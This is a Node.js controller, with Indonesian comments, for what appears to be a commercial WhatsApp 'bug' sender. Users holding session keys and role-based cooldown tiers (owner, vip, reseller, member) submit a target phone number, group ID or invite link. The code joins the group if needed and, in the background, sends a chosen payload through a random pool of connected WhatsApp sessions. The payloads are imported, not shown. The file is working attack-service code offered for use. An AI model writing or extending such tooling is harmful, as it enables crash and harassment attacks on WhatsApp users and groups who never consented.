const path = require('path');
const fs = require('fs');
const {
  loadDatabase,
  saveDatabase,
  activeKeys,
  saveUserLog,
  getAllActiveCreds,
  getActiveCredsInFolder
} = require('../services/database.service');
const { SESSION_PATH } = require('../config/constants');
const {
  activeConnections,
  checkActiveSessionInFolder
} = require('../services/whatsapp.service');
const { sendBugPayload } = require('../payloads');
const logger = require('../utils/logger');

const bugController = {
  // GET /sendBug
  sendBug: async (req, res) => {
    try {
      const key = req.query?.key || req.body?.key;
      const bug = req.query?.bug || req.query?.bug_id || req.query?.payload || 'hai';
      let target = req.query?.target || req.body?.target;

      if (!key) {
        logger.warn('BUG', `Bug request rejected: Key is required`);
        return res.json({ status: false, valid: false, message: 'Session key is required.' });
      }

      const keyInfo = activeKeys[key];
      if (!keyInfo) {
        logger.warn('BUG', `Bug request rejected: Invalid session key '${key}'`);
        return res.json({ status: false, valid: false, message: 'Session key tidak valid atau telah kadaluarsa.' });
      }

      const db = loadDatabase();
      const user = db.find(u => u.username.toLowerCase() === keyInfo.username.toLowerCase()) || {
      username: keyInfo.username,
      role: keyInfo.role || 'member'
    };

    // Role Cooldowns (disesuaikan dengan role sistem saat ini: owner, vip, reseller, member)
    const roleCooldowns = {
      owner: 0,       // Owner: 0 detik (Tanpa jeda / cooldown bebas)
      vip: 30,        // VIP: 30 detik
      reseller: 60,   // Reseller: 60 detik (1 menit)
      member: 180,    // Member: 180 detik (3 menit)
      admin: 30,      // Fallback legacy
    };
    const role = (user.role || keyInfo.role || "member").toLowerCase();
    const cooldownSeconds = roleCooldowns[role] !== undefined ? roleCooldowns[role] : 60;

    if (!user.lastSend) user.lastSend = 0;

    const now = Date.now();
    const diffSeconds = Math.floor((now - user.lastSend) / 1000);
    if (cooldownSeconds > 0 && diffSeconds < cooldownSeconds) {
      const waitTime = cooldownSeconds - diffSeconds;
      logger.warn('BUG', `User '${user.username}' cooldown active (wait: ${waitTime}s)`);
      return res.json({
        status: false,
        valid: true,
        sended: false,
        cooldown: true,
        wait: waitTime,
        message: `Cooldown aktif! Harap tunggu ${waitTime} detik lagi.`
      });
    }

    // Respon Cepat
    user.lastSend = now;
    saveDatabase(db);
    logger.info('BUG', `Dispatching payload '${bug}' for '${user.username}' (Role: ${role}) to target: ${target}`);

    res.json({
      status: true,
      valid: true,
      sended: true,
      cooldown: false,
      role,
      message: `Payload '${bug}' berhasil diproses ke target ${target}.`
    });

    // Kirim Bug di Background
    setImmediate(async () => {
      saveUserLog(
        user.username,
        "bug",
        `Kirim Pesan: ${(bug || '').toUpperCase()}`,
        `Target: ${target} | Role: ${user.role}`
      );

      const attemptSend = async (sock, retry = false) => {
        try {
          let targetJid = "";
          const groupRegex = /chat\.whatsapp\.com\/([A-Za-z0-9]+)/;

          if (groupRegex.test(target)) {
            const inviteCode = target.match(groupRegex)[1];
            let groupInfo;
            try {
              groupInfo = await sock.groupGetInviteInfo(inviteCode);
            } catch (e) {
              throw new Error("Invite group invalid or expired");
            }

            targetJid = groupInfo.id;
            try {
              await sock.groupAcceptInvite(inviteCode);
            } catch (e) {
              // Group already joined or skipped
            }
          } else if (target.endsWith("@g.us")) {
            targetJid = target;
          } else {
            const cleanNumber = target.replace(/\D/g, "");
            targetJid = cleanNumber + "@s.whatsapp.net";
          }

          await sendBugPayload(sock, bug, targetJid);
          logger.info('BUG', `Payload '${bug}' successfully delivered to ${targetJid} (User: ${user.username})`);
          return true;
        } catch (err) {
          logger.warn('BUG', `Delivery attempt error: ${err.message}`);

          if (!retry) {
            const retrySock = await checkActiveSessionInFolder(user.username);
            if (retrySock) return await attemptSend(retrySock, true);
          }
          logger.error('BUG', `Failed to send payload '${bug}' to ${target}: ${err.message}`);
          return false;
        }
      };

      // Pemilihan Sender (Global / Private)
      let sock;
      let senderMode = (req.query.senderMode || req.query.mode || 'private').toLowerCase();

      logger.info('BUG', `Sender mode: '${senderMode}' for user '${user.username}'`);

      if (senderMode === 'global') {
        let availableSocks = [];

        // 1. Ambil langsung dari seluruh activeConnections memory
        for (const s of Object.values(activeConnections)) {
          if (s && !availableSocks.includes(s)) {
            availableSocks.push(s);
          }
        }

        // 2. Scan sesi dari getAllActiveCreds()
        const allCreds = getAllActiveCreds();
        for (const c of allCreds) {
          const s = activeConnections[c.id] || activeConnections[c.sessionName];
          if (s && !availableSocks.includes(s)) {
            availableSocks.push(s);
          }
        }

        if (availableSocks.length === 0) {
          logger.warn('BUG', `Global sender pool empty: No active WhatsApp connections available on server`);
          return;
        }

        sock = availableSocks[Math.floor(Math.random() * availableSocks.length)];
        logger.info('BUG', `Global sender selected from pool of ${availableSocks.length} connections (User: ${user.username})`);
      } else {
        sock = await checkActiveSessionInFolder(user.username);
        if (!sock) {
          logger.warn('BUG', `Private sender offline: No active connection for user '${user.username}'. Trying fallback to active global sender.`);
          const allActive = Object.values(activeConnections).filter(Boolean);
          if (allActive.length > 0) {
            sock = allActive[Math.floor(Math.random() * allActive.length)];
            logger.info('BUG', `Fallback to active global sender successful for '${user.username}'`);
          } else {
            logger.warn('BUG', `No online WhatsApp senders available on server`);
            return;
          }
        }
      }

      await attemptSend(sock);
    });
    } catch (err) {
      logger.error('BUG', `Error executing sendBug: ${err.message}`);
      return res.json({
        status: false,
        valid: false,
        message: `Terjadi kesalahan internal: ${err.message}`
      });
    }
  }
};

module.exports = bugController;
